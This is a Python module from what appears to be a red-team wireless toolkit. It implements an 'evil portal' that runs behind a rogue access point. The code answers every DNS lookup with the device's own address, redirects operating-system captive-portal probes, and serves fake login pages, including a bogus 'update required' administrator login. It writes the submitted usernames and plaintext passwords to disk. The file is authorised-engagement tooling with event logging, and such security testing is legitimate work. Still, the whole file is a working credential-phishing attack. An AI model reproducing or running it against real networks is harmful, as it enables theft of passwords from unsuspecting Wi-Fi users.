# Copyright (c) 2026, Kara Zajac
# SPDX-License-Identifier: BSD-3-Clause
"""The captive / evil portal — DNS and a web server behind the rogue AP.

Once a client associates to the rogue access point (rogueap.py) and routes out
through the uplink (the firewall's CLIENTS zone and NAT, M2), the portal is what
stands in front of it: a DNS server that resolves every name to the device, and
a web server that answers the operating systems' captive-portal probes so the
"sign in to the network" sheet opens, serves a configurable sign-in page, and
captures what a client submits. It is the payload of the man-in-the-middle flow.

It puts **nothing on the air** itself — it rides behind the rogue AP, which is
the transmitting module and the gated one — so ``transmits`` is false. But it is
an engagement action: its start, its stop and every capture go into the
engagement log, and the submitted credentials are kept as evidence under the
state directory. The DNS responder and the page are pure and unit-tested; the
module wires them onto the audit interface.

The plumbing that makes a real client *land* here — DHCP for the AP's clients, a
firewall rule admitting the client zone to the portal's own DNS and HTTP, and a
redirect of stray traffic — is the next increment; this one builds the services
and the capture, verified by driving them directly.
"""
import hashlib
import http.server
import json
import os
import socket
import struct
import threading
import time
import urllib.parse

from . import radio
from .module import Module, ModuleError, audit_wifi, register

A_RECORD = 1
AAAA_RECORD = 28


# --- the DNS responder (pure): resolve every A query to the portal --------

def dns_question(query):
    """(name, qtype, qclass, end-offset) of @query's first question, or None if
    it cannot be parsed (too short, truncated, or a compressed question name)."""
    if len(query) < 12:
        return None
    (qdcount,) = struct.unpack_from("!H", query, 4)
    if qdcount < 1:
        return None
    off, labels = 12, []
    while True:
        if off >= len(query):
            return None
        n = query[off]
        if n == 0:
            off += 1
            break
        if n & 0xc0:                        # a compression pointer: not here
            return None
        off += 1
        if off + n > len(query):
            return None
        labels.append(query[off:off + n].decode("latin-1"))
        off += n
    if off + 4 > len(query):
        return None
    qtype, qclass = struct.unpack_from("!HH", query, off)
    return ".".join(labels), qtype, qclass, off + 4


def dns_response(query, ip, ttl=60):
    """an answer to @query pointing an A query at @ip (resolve-all, the captive
    technique); AAAA and other types get NODATA so the client falls to IPv4.
    None if @query cannot be parsed."""
    q = dns_question(query)
    if q is None:
        return None
    _, qtype, _, qend = q
    ident = query[0:2]
    rd = query[2] & 0x01                     # keep the client's recursion bit
    flags = struct.pack("!BB", 0x84 | rd, 0x80)   # QR=1, AA=1 (+RD); RA=1
    if qtype == A_RECORD:
        ancount = 1
        answer = (b"\xc0\x0c" + struct.pack("!HHIH", A_RECORD, 1, ttl, 4) +
                  socket.inet_aton(ip))
    else:
        ancount, answer = 0, b""
    header = ident + flags + struct.pack("!HHHH", 1, ancount, 0, 0)
    return header + query[12:qend] + answer


class _DNSServer:
    """a tiny UDP DNS server bound to one address, answering with @resolver"""

    def __init__(self, ip, port, resolver):
        self.ip, self.port, self.resolver = ip, port, resolver
        self._sock = None
        self._thread = None
        self._stop = threading.Event()

    def start(self):
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        s.bind((self.ip, self.port))
        self.port = s.getsockname()[1]      # resolve an ephemeral (0) port
        s.settimeout(0.3)
        self._sock = s
        self._stop.clear()
        self._thread = threading.Thread(target=self._loop, daemon=True)
        self._thread.start()

    def _loop(self):
        while not self._stop.is_set():
            try:
                data, addr = self._sock.recvfrom(2048)
            except socket.timeout:
                continue
            except OSError:
                break
            try:
                resp = self.resolver(data)
            except Exception:
                resp = None
            if resp:
                try:
                    self._sock.sendto(resp, addr)
                except OSError:
                    pass

    def stop(self):
        self._stop.set()
        if self._thread:
            self._thread.join(timeout=1.5)
        if self._sock:
            try:
                self._sock.close()
            except OSError:
                pass
        self._sock = self._thread = None


# --- the web server: captive-portal probes, the page, the capture ---------

def parse_form(body):
    """a POSTed urlencoded form as a flat {field: first-value} dict"""
    out = {}
    for k, vs in urllib.parse.parse_qs(body.decode("utf-8", "replace"),
                                       keep_blank_values=True).items():
        out[k] = vs[0] if vs else ""
    return out


def _esc(s):
    return (s.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")
            .replace('"', "&quot;"))


# A small library of generic, clean-room captive-portal templates. Every one
# posts the fields the client fills to /submit, where the module records them as
# evidence; they differ only in framing and which fields they ask for. None
# impersonate a real brand (no third-party names, logos or styling): they are
# the neutral lures a captive portal uses — a sign-in, a voucher, a terms gate,
# an "update required" page.

def _shell(title, body):
    """the chrome (doctype, head, the card CSS) every template shares"""
    t = _esc(title)
    return f"""<!doctype html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>{t}</title>
<style>
  :root {{ color-scheme: light dark; }}
  body {{ font-family: system-ui, sans-serif; margin: 0;
         display: grid; place-items: center; min-height: 100vh;
         background: #f4f5f7; color: #1a1a1a; }}
  @media (prefers-color-scheme: dark) {{
    body {{ background: #15171a; color: #f0f0f0; }}
    .card {{ background: #1f2227 !important; }}
    input {{ background: #15171a; color: #f0f0f0; border-color: #3a3f47; }}
  }}
  .card {{ background: #fff; padding: 2rem; border-radius: 12px;
          box-shadow: 0 6px 24px rgba(0,0,0,.12); width: min(92vw, 22rem); }}
  h1 {{ font-size: 1.3rem; margin: 0 0 .4rem; }}
  p {{ margin: 0 0 1.2rem; opacity: .8; font-size: .95rem; }}
  label {{ display: block; margin: 0 0 .9rem; font-size: .85rem; }}
  input {{ width: 100%; box-sizing: border-box; margin-top: .3rem;
          padding: .6rem; border: 1px solid #ccc; border-radius: 8px;
          font-size: 1rem; }}
  .agree {{ display: flex; align-items: center; gap: .5rem; margin: 0 0 1rem;
           font-size: .85rem; }}
  .agree input {{ width: auto; margin: 0; }}
  button {{ width: 100%; padding: .7rem; border: 0; border-radius: 8px;
           background: #c0392b; color: #fff; font-size: 1rem;
           cursor: pointer; }}
</style></head>
<body><main class="card">{body}
</main></body></html>
"""


def _inp(label, name, type_="text", extra=""):
    return (f'<label>{_esc(label)}<input name="{name}" type="{type_}" '
            f'{extra}></label>')


def _form(inner, button):
    return (f'<form method="POST" action="/submit">{inner}'
            f'<button type="submit">{button}</button></form>')


def _signin(title, message):
    return _shell(title, f"<h1>{_esc(title)}</h1><p>{_esc(message)}</p>" + _form(
        _inp("Username or email", "username", "text",
             'autocomplete="username" autofocus')
        + _inp("Password", "password", "password",
               'autocomplete="current-password"'), "Connect"))


def _email(title, message):
    return _shell(title, f"<h1>{_esc(title)}</h1><p>{_esc(message)}</p>" + _form(
        _inp("Email address", "email", "email", 'autocomplete="email" autofocus')
        + _inp("Password", "password", "password",
               'autocomplete="current-password"'), "Sign in"))


def _voucher(title, message):
    return _shell(title, f"<h1>{_esc(title)}</h1><p>{_esc(message)}</p>" + _form(
        _inp("Room or guest number", "room", "text", "autofocus")
        + _inp("Access code", "code", "text"), "Connect"))


def _update(title, message):
    return _shell(title, f"<h1>{_esc(title)}</h1><p>{_esc(message)}</p>" + _form(
        _inp("Administrator username", "username", "text",
             'autocomplete="username" autofocus')
        + _inp("Administrator password", "password", "password",
               'autocomplete="current-password"'), "Install update"))


def _terms(title, message):
    return _shell(title, f"<h1>{_esc(title)}</h1><p>{_esc(message)}</p>" + _form(
        _inp("Name", "name", "text", "autofocus")
        + _inp("Email address", "email", "email", 'autocomplete="email"')
        + '<div class="agree"><input type="checkbox" name="agree" value="yes" '
          'id="agree" required><label for="agree" style="margin:0">I agree to '
          'the terms of service</label></div>', "Accept &amp; Connect"))


TEMPLATES = {"signin": _signin, "email": _email, "voucher": _voucher,
             "update": _update, "terms": _terms}
TEMPLATE_LABELS = {
    "signin": "Sign-in (username + password)",
    "email": "Email sign-in (email + password)",
    "voucher": "Guest voucher (room + access code)",
    "update": "Update required (admin login)",
    "terms": "Accept terms (name + email + agree)",
}


def page_html(title, message, template="signin"):
    """the captive sign-in page for @template (default: the generic sign-in)"""
    return TEMPLATES.get(template, _signin)(title, message)


def thanks_html(title):
    t = _esc(title)
    return (f"<!doctype html><html lang=\"en\"><head><meta charset=\"utf-8\">"
            f"<meta name=\"viewport\" content=\"width=device-width, "
            f"initial-scale=1\"><title>{t}</title></head><body "
            f"style=\"font-family:system-ui,sans-serif;text-align:center;"
            f"margin-top:4rem\"><h1>Connecting…</h1>"
            f"<p>You are now connected.</p></body></html>")


class _PortalHTTP(http.server.ThreadingHTTPServer):
    allow_reuse_address = True
    daemon_threads = True
    module = None                           # the Portal, set on bind


class _PortalHandler(http.server.BaseHTTPRequestHandler):
    server_version = "pomegranate-portal"

    _PAGE_PATHS = ("/", "/portal", "/index.html", "/login")
    _SUBMIT_PATHS = ("/submit", "/login")

    def _body(self, code, html, extra=None):
        b = html.encode("utf-8")
        self.send_response(code)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(b)))
        self.send_header("Cache-Control", "no-store")
        for k, v in (extra or {}).items():
            self.send_header(k, v)
        self.end_headers()
        if self.command != "HEAD":
            self.wfile.write(b)

    def _redirect(self):
        self.send_response(302)
        self.send_header("Location", self.server.module.portal_url())
        self.send_header("Content-Length", "0")
        self.send_header("Cache-Control", "no-store")
        self.end_headers()

    def do_GET(self):
        m = self.server.module
        path = self.path.split("?", 1)[0]
        if path in self._PAGE_PATHS:
            self._body(200, m.page())
        else:
            self._redirect()                # an OS captive probe -> show portal

    do_HEAD = do_GET

    def do_POST(self):
        m = self.server.module
        path = self.path.split("?", 1)[0]
        if path not in self._SUBMIT_PATHS:
            self._redirect()
            return
        try:
            n = int(self.headers.get("Content-Length") or 0)
        except ValueError:
            n = 0
        body = self.rfile.read(n) if 0 < n <= (1 << 16) else b""
        m.capture_credentials(parse_form(body), self.client_address[0])
        self._body(200, m.thanks())

    def log_message(self, *a):
        pass                                 # no per-request logging


# --- the module ------------------------------------------------------------

@register
class Portal(Module):
    NAME = "portal"
    SIDE = "red"
    INTERFACES = ("audit",)
    TRANSMITS = False

    def __init__(self, core):
        super().__init__(core)
        self._cidr = "10.42.0.1/24"
        self._ip = "10.42.0.1"
        self._title = "Wi-Fi Login"
        self._message = "Sign in to connect to the internet."
        self._template = "signin"
        self._dns = True
        self._http_port = 80
        self._dns_port = 53
        self._iface = None
        self._http = None
        self._dnssrv = None
        self._running = False
        self._started = None
        self._error = None
        self._dns_error = None
        self._captures = []

    # --- lifecycle -----------------------------------------------------

    def configure(self, address=None, title=None, message=None, dns=None,
                  http_port=None, dns_port=None, template=None):
        if self._running:
            raise ModuleError("portal: configure it before starting it")
        if template is not None:
            tmpl = str(template)
            if tmpl not in TEMPLATES:
                raise ModuleError(
                    f"portal: unknown template {template!r}; choose from "
                    + ", ".join(sorted(TEMPLATES)))
            self._template = tmpl
        if address is not None:
            cidr = str(address)
            ip = cidr.split("/", 1)[0]
            try:
                socket.inet_aton(ip)
            except OSError:
                raise ModuleError(f"portal: bad address {address!r}")
            self._cidr = cidr if "/" in cidr else cidr + "/24"
            self._ip = ip
        if title is not None:
            self._title = str(title)
        if message is not None:
            self._message = str(message)
        if dns is not None:
            self._dns = (dns.lower() not in ("0", "false", "no", "off")
                         if isinstance(dns, str) else bool(dns))
        if http_port is not None:
            self._http_port = int(http_port)
        if dns_port is not None:
            self._dns_port = int(dns_port)

    def start(self):
        if self._running:
            return
        if not radio.ip_path():
            raise ModuleError("portal: ip not found (cannot assign the "
                              "portal address)")
        iface = audit_wifi(self.core.state_dir)
        if not iface:
            raise ModuleError("portal: no audit radio — give a Wi-Fi interface "
                              "the audit role first (the portal rides behind "
                              "the rogue AP on it)")
        if not radio.address_add(iface, self._cidr):
            raise ModuleError(f"portal: could not put {self._cidr} on {iface}")
        try:                                # the web server is the portal itself
            self._start_http()
        except OSError as e:
            self._teardown(iface)
            self._error = str(e)
            raise ModuleError(f"portal: {e}")
        self._dns_error = None
        if self._dns:                       # DNS is best-effort: a busy :53 (a
            try:                            # resolver on the box) must not sink
                self._start_dns()           # the web portal
            except OSError as e:
                self._dns_error = str(e)
        self._iface, self._running, self._error = iface, True, None
        self._started = time.time()
        self.core.log_event(event="portal.start", address=self._cidr,
                            iface=iface, dns=self._dns, title=self._title)

    def _start_http(self):
        srv = _PortalHTTP((self._ip, self._http_port), _PortalHandler)
        srv.module = self
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        self._http = srv

    def _start_dns(self):
        d = _DNSServer(self._ip, self._dns_port,
                       lambda data: dns_response(data, self._ip))
        d.start()
        self._dnssrv = d

    def _teardown(self, iface):
        if self._http:
            try:
                self._http.shutdown()
                self._http.server_close()
            except Exception:
                pass
            self._http = None
        if self._dnssrv:
            self._dnssrv.stop()
            self._dnssrv = None
        if iface:
            radio.address_del(iface, self._cidr)

    def stop(self):
        was, iface = self._running, self._iface
        self._teardown(iface)
        self._running, self._iface = False, None
        if was:
            self.core.log_event(event="portal.stop", address=self._cidr)

    def running(self):
        return self._running

    # --- the page and the capture --------------------------------------

    def portal_url(self):
        if self._http_port == 80:
            return f"http://{self._ip}/"
        return f"http://{self._ip}:{self._http_port}/"

    def page(self):
        return page_html(self._title, self._message, self._template)

    def thanks(self):
        return thanks_html(self._title)

    def capture_credentials(self, fields, client):
        """record a submitted login: the full form to the on-disk evidence
        file, and the username plus a hash (never the plaintext password) to the
        engagement log and the API."""
        user = (fields.get("username") or fields.get("user")
                or fields.get("email") or fields.get("name")
                or fields.get("room") or "")
        pw = fields.get("password") or fields.get("pass") or ""
        ts = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
        h = hashlib.sha256(f"{user}:{pw}".encode("utf-8")).hexdigest()
        rec = {"ts": ts, "client": client, "fields": fields, "hash": h}
        capdir = os.path.join(self.core.state_dir, "captures")
        try:
            os.makedirs(capdir, exist_ok=True)
            with open(os.path.join(capdir, "portal.jsonl"), "a") as f:
                f.write(json.dumps(rec) + "\n")
        except OSError:
            pass
        self._captures.append({"ts": ts, "client": client, "username": user,
                               "hash": h})
        self.core.log_event(event="portal.capture", client=client,
                            username=user, hash=h)

    def captures(self):
        return list(self._captures)

    def status(self):
        capfile = os.path.join(self.core.state_dir, "captures", "portal.jsonl")
        return {"address": self._cidr, "ip": self._ip, "dns": self._dns,
                "http_port": self._http_port, "dns_port": self._dns_port,
                "iface": self._iface, "running": self._running,
                "title": self._title, "message": self._message,
                "template": self._template,
                "templates": [{"name": k, "label": TEMPLATE_LABELS[k]}
                              for k in TEMPLATES],
                "url": self.portal_url(),
                "dns_up": bool(self._dnssrv), "dns_error": self._dns_error,
                "captures": len(self._captures),
                "file": capfile if self._captures else None,
                "error": self._error}
